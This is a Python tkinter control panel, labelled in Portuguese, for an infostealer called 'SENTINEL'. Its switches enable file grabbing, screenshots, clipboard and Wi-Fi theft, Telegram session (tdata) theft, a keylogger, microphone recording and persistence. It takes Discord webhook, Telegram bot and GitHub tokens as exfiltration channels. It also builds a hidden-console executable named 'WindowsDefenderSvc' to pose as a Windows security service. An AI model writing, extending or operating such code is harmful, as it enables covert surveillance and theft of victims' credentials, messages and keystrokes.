"""Painel de controle (tkinter, tema escuro). Abre com: python run.py --gui"""

import json
import os
import queue
import subprocess
import sys
import threading
import tkinter as tk
from tkinter import messagebox

from . import util
from .config import CONFIG, ROOT

BG, PANEL, LINE = "#0b0f14", "#131a23", "#1f2a37"
FG, MUTED, ACCENT, OK, WARN, RED = "#e6edf3", "#8b949e", "#2f81f7", "#3fb950", "#d29922", "#f85149"

TOGGLES = [
    ("grab_files", "Arquivos"),
    ("screenshot", "Screenshot"),
    ("clipboard", "Clipboard"),
    ("wifi", "Wi-Fi"),
    ("telegram_tdata", "Telegram tdata"),
    ("keylogger", "Keylogger"),
    ("audio", "Áudio (microfone)"),
    ("processes", "Processos"),
    ("report", "Relatório HTML"),
    ("persistence", "Persistência"),
]


class App(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("SENTINEL — painel de coleta")
        self.geometry("1000x700")
        self.minsize(880, 620)
        self.configure(bg=BG)
        self.vars = {}
        self.queue = queue.Queue()
        self.busy = False
        util.add_sink(self.queue.put)
        self._build()
        self.after(120, self._drain)
        self.protocol("WM_DELETE_WINDOW", self._close)

    # ---------------------------------------------------------- layout
    def _label(self, parent, text, size=9, color=MUTED, bold=False, bg=None):
        return tk.Label(parent, text=text, bg=bg or parent["bg"], fg=color,
                        font=("Segoe UI", size, "bold" if bold else "normal"),
                        anchor="w", justify="left")

    def _entry(self, parent, key, initial=""):
        wrap = tk.Frame(parent, bg=BG, highlightthickness=1, highlightbackground=LINE,
                        highlightcolor=ACCENT)
        wrap.pack(fill="x", pady=(0, 10))
        var = tk.StringVar(value=initial)
        ent = tk.Entry(wrap, textvariable=var, bg=BG, fg=FG, insertbackground=FG,
                       relief="flat", font=("Consolas", 9), bd=6)
        ent.pack(fill="x")
        self.vars[key] = var
        return ent

    def _build(self):
        head = tk.Frame(self, bg=PANEL, height=64)
        head.pack(fill="x")
        head.pack_propagate(False)
        self._label(head, "SENTINEL", 18, FG, True, PANEL).pack(side="left", padx=(22, 10), pady=16)
        self._label(head, "painel de coleta", 10, MUTED, False, PANEL).pack(side="left", pady=22)
        self.status = self._label(head, "● ocioso", 9, MUTED, False, PANEL)
        self.status.pack(side="right", padx=22)

        body = tk.Frame(self, bg=BG)
        body.pack(fill="both", expand=True, padx=18, pady=16)

        left = tk.Frame(body, bg=PANEL, highlightthickness=1, highlightbackground=LINE)
        left.pack(side="left", fill="y", padx=(0, 14), ipadx=4)
        self._label(left, "MÓDULOS", 8, MUTED, True, PANEL).pack(anchor="w", padx=14, pady=(14, 8))
        for key, text in TOGGLES:
            var = tk.BooleanVar(value=bool(CONFIG.get(key)))
            self.vars[key] = var
            tk.Checkbutton(left, text=" " + text, variable=var, bg=PANEL, fg=FG,
                           activebackground=PANEL, activeforeground=ACCENT,
                           selectcolor=BG, font=("Segoe UI", 9), anchor="w",
                           relief="flat", bd=0, highlightthickness=0,
                           cursor="hand2").pack(fill="x", padx=10)

        self._label(left, "KEYLOGGER (s)", 8, MUTED, True, PANEL).pack(anchor="w", padx=14, pady=(14, 2))
        self.kl_sec = tk.Spinbox(left, from_=5, to=600, increment=5, width=8,
                                 bg=BG, fg=FG, buttonbackground=PANEL, relief="flat",
                                 font=("Consolas", 9), insertbackground=FG)
        self.kl_sec.delete(0, "end")
        self.kl_sec.insert(0, str(CONFIG.get("keylogger_seconds", 45)))
        self.kl_sec.pack(anchor="w", padx=14, pady=(0, 12))

        right = tk.Frame(body, bg=BG)
        right.pack(side="left", fill="both", expand=True)

        self._label(right, "DISCORD WEBHOOK", 8, MUTED, True).pack(anchor="w")
        self._entry(right, "webhook", CONFIG.get("webhook", ""))
        self._label(right, "TELEGRAM TOKEN  ·  CHAT ID", 8, MUTED, True).pack(anchor="w")
        self._entry(right, "tg_token", CONFIG.get("telegram", {}).get("token", ""))
        self._entry(right, "tg_chat", CONFIG.get("telegram", {}).get("chat_id", ""))
        self._label(right, "GITHUB TOKEN  ·  REPO (user/repo)", 8, MUTED, True).pack(anchor="w")
        self._entry(right, "gh_token", CONFIG.get("github", {}).get("token", ""))
        self._entry(right, "gh_repo", CONFIG.get("github", {}).get("repo", ""))

        self._label(right, "LOG", 8, MUTED, True).pack(anchor="w", pady=(6, 4))
        logwrap = tk.Frame(right, bg=BG, highlightthickness=1, highlightbackground=LINE)
        logwrap.pack(fill="both", expand=True)
        self.log = tk.Text(logwrap, bg=BG, fg="#9fb0c0", insertbackground=FG,
                           relief="flat", font=("Consolas", 9), wrap="word", bd=6,
                           state="disabled")
        scroll = tk.Scrollbar(logwrap, command=self.log.yview, bg=PANEL,
                              troughcolor=BG, bd=0, relief="flat")
        self.log.configure(yscrollcommand=scroll.set)
        scroll.pack(side="right", fill="y")
        self.log.pack(side="left", fill="both", expand=True)

        bar = tk.Frame(self, bg=BG)
        bar.pack(fill="x", padx=18, pady=(0, 16))
        self.btn_run = tk.Button(bar, text="COLETAR AGORA", command=self.run_collect,
                                 bg=ACCENT, fg="white", relief="flat", bd=0,
                                 font=("Segoe UI", 9, "bold"), padx=18, pady=9,
                                 activebackground="#1f6feb", cursor="hand2")
        self.btn_run.pack(side="left")
        tk.Button(bar, text="SALVAR CONFIG", command=self.save_config, bg=PANEL, fg=FG,
                  relief="flat", bd=0, font=("Segoe UI", 9), padx=16, pady=9,
                  highlightthickness=1, highlightbackground=LINE,
                  activebackground=LINE, cursor="hand2").pack(side="left", padx=10)
        tk.Button(bar, text="BUILD .EXE", command=self.run_build, bg=PANEL, fg=FG,
                  relief="flat", bd=0, font=("Segoe UI", 9), padx=16, pady=9,
                  highlightthickness=1, highlightbackground=LINE,
                  activebackground=LINE, cursor="hand2").pack(side="left")

    # ---------------------------------------------------------- helpers
    def _drain(self):
        while True:
            try:
                line = self.queue.get_nowait()
            except queue.Empty:
                break
            self.log.configure(state="normal")
            self.log.insert("end", line + "\n")
            self.log.see("end")
            self.log.configure(state="disabled")
        self.after(120, self._drain)

    def _set_status(self, text, color=MUTED):
        self.status.configure(text=text, fg=color)

    def _apply(self):
        for key, _ in TOGGLES:
            var = self.vars.get(key)
            if isinstance(var, tk.BooleanVar):
                CONFIG[key] = bool(var.get())
        try:
            CONFIG["keylogger_seconds"] = max(1, int(self.kl_sec.get()))
        except ValueError:
            CONFIG["keylogger_seconds"] = 45
        CONFIG["webhook"] = self.vars["webhook"].get().strip()
        CONFIG["telegram"]["token"] = self.vars["tg_token"].get().strip()
        CONFIG["telegram"]["chat_id"] = self.vars["tg_chat"].get().strip()
        CONFIG["github"]["token"] = self.vars["gh_token"].get().strip()
        CONFIG["github"]["repo"] = self.vars["gh_repo"].get().strip()

    def save_config(self):
        self._apply()
        data = {
            "webhook": CONFIG["webhook"],
            "telegram": CONFIG["telegram"],
            "github": CONFIG["github"],
            "keylogger_seconds": CONFIG["keylogger_seconds"],
            **{k: CONFIG[k] for k, _ in TOGGLES},
        }
        path = os.path.join(ROOT, "config.local.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
        self.queue.put(f"[cfg] salvo em {os.path.basename(path)}")
        self._set_status("● config salva", OK)

    # ---------------------------------------------------------- ações
    def run_collect(self):
        if self.busy:
            return
        self._apply()
        self.busy = True
        self._set_status("● coletando…", WARN)
        self.btn_run.configure(state="disabled", bg=LINE)
        threading.Thread(target=self._worker, daemon=True).start()

    def _worker(self):
        from . import main as core
        try:
            core.main()
            self.queue.put("[ok] coleta finalizada")
            self.after(0, self._set_status, "● concluído", OK)
        except Exception as e:
            self.queue.put(f"[erro] {e}")
            self.after(0, self._set_status, "● falhou", RED)
        finally:
            self.busy = False
            self.after(0, lambda: self.btn_run.configure(state="normal", bg=ACCENT))

    def run_build(self):
        if self.busy:
            return
        self.busy = True
        self._set_status("● compilando…", WARN)
        threading.Thread(target=self._build_worker, daemon=True).start()

    def _build_worker(self):
        cmd = [sys.executable, "-m", "PyInstaller", "--onefile", "--noconsole",
               "--name", "WindowsDefenderSvc", "run.py", "--paths", "."]
        self.queue.put(f"[build] {' '.join(cmd)}")
        try:
            proc = subprocess.run(cmd, cwd=ROOT, capture_output=True, text=True, timeout=900)
            tail = (proc.stdout or "")[-3000:] + (proc.stderr or "")[-1500:]
            for line in tail.splitlines()[-25:]:
                self.queue.put(f"[build] {line}")
            if proc.returncode == 0:
                self.queue.put(f"[build] pronto: {os.path.join('dist', 'WindowsDefenderSvc.exe')}")
                self.after(0, self._set_status, "● build ok", OK)
            else:
                self.after(0, self._set_status, "● build falhou", RED)
        except Exception as e:
            self.queue.put(f"[build] erro: {e}")
            self.after(0, self._set_status, "● build falhou", RED)
        finally:
            self.busy = False

    def _close(self):
        if self.busy and not messagebox.askokcancel("SENTINEL", "Coleta em andamento. Sair?"):
            return
        self.destroy()


def run() -> None:
    App().mainloop()